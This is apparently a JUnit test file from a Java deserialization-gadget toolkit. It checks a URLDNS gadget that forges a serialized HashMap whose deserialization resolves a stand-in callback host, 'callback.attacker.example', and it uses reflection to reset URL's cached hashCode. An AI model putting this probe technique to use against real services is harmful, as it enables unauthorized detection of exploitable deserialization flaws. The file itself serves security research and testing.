package labs.fecai.deserf.gadgets;

import labs.fecai.deserf.core.ProbeCountingFactory;
import labs.fecai.deserf.core.Serde;
import labs.fecai.deserf.core.SilentUrlHandler;
import labs.fecai.deserf.core.StreamHeader;
import org.junit.jupiter.api.BeforeAll;
import org.junit.jupiter.api.Test;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.net.URL;
import java.util.HashMap;
import java.util.Map;

import static org.junit.jupiter.api.Assertions.assertEquals;

class UrlDnsCallbackTest {

    private static final String SPEC = "http://callback.attacker.example/probe";

    @BeforeAll
    static void installCountingFactory() {
        ProbeCountingFactory.installOnce();
    }

    @Test
    void forgeTouchesNoStreamFactoryHandler() {
        ProbeCountingFactory.resetCounters();
        byte[] bytes = new UrlDnsGadget().forge(Map.of(UrlDnsGadget.OPTION_URL, SPEC));
        assertEquals(0, ProbeCountingFactory.creations());
        assertEquals(0, ProbeCountingFactory.lookups());
        assertEquals("ac ed 00 05", StreamHeader.inspect(bytes).actual());
    }

    @Test
    void deserializationResolvesHostExactlyOnce() throws Exception {
        byte[] bytes = new UrlDnsGadget().forge(Map.of(UrlDnsGadget.OPTION_URL, SPEC));
        ProbeCountingFactory.resetCounters();
        Serde.fromBytes(bytes);
        assertEquals(1, ProbeCountingFactory.lookups());
    }

    @Test
    void cachedHashShortCircuitsDeserialization() throws Exception {
        byte[] bytes = serializeCachedGraph();
        ProbeCountingFactory.resetCounters();
        Serde.fromBytes(bytes);
        assertEquals(0, ProbeCountingFactory.lookups());
    }

    @Test
    void urlHashCodeDelegatesToHandlerResolve() throws Exception {
        CountingHandler handler = new CountingHandler();
        URL url = silentUrl(SPEC, handler);
        assertEquals(-1, deferredHash(url));
        deferredHash(url, -1);
        url.hashCode();
        assertEquals(1, handler.resolves.get());
        url.hashCode();
        assertEquals(1, handler.resolves.get());
    }

    private byte[] serializeCachedGraph() throws IOException {
        URL url = silentUrl(SPEC, new SilentUrlHandler());
        Map<URL, String> graph = new HashMap<>();
        graph.put(url, "deserf");
        ByteArrayOutputStream buffer = new ByteArrayOutputStream();
        try (ObjectOutputStream stream = new ObjectOutputStream(buffer)) {
            stream.writeObject(graph);
        }
        return buffer.toByteArray();
    }

    @SuppressWarnings("deprecation")
    private URL silentUrl(String spec, java.net.URLStreamHandler handler) throws IOException {
        return new URL(null, spec, handler);
    }

    private static final class CountingHandler extends java.net.URLStreamHandler {

        final java.util.concurrent.atomic.AtomicInteger resolves = new java.util.concurrent.atomic.AtomicInteger();

        @Override
        protected java.net.URLConnection openConnection(URL url) {
            return null;
        }

        @Override
        protected synchronized java.net.InetAddress getHostAddress(URL url) {
            resolves.incrementAndGet();
            return null;
        }
    }

    private static int deferredHash(URL url) throws Exception {
        Field field = URL.class.getDeclaredField("hashCode");
        field.setAccessible(true);
        return field.getInt(url);
    }

    private static void deferredHash(URL url, int value) throws Exception {
        Field field = URL.class.getDeclaredField("hashCode");
        field.setAccessible(true);
        field.setInt(url, value);
    }
}
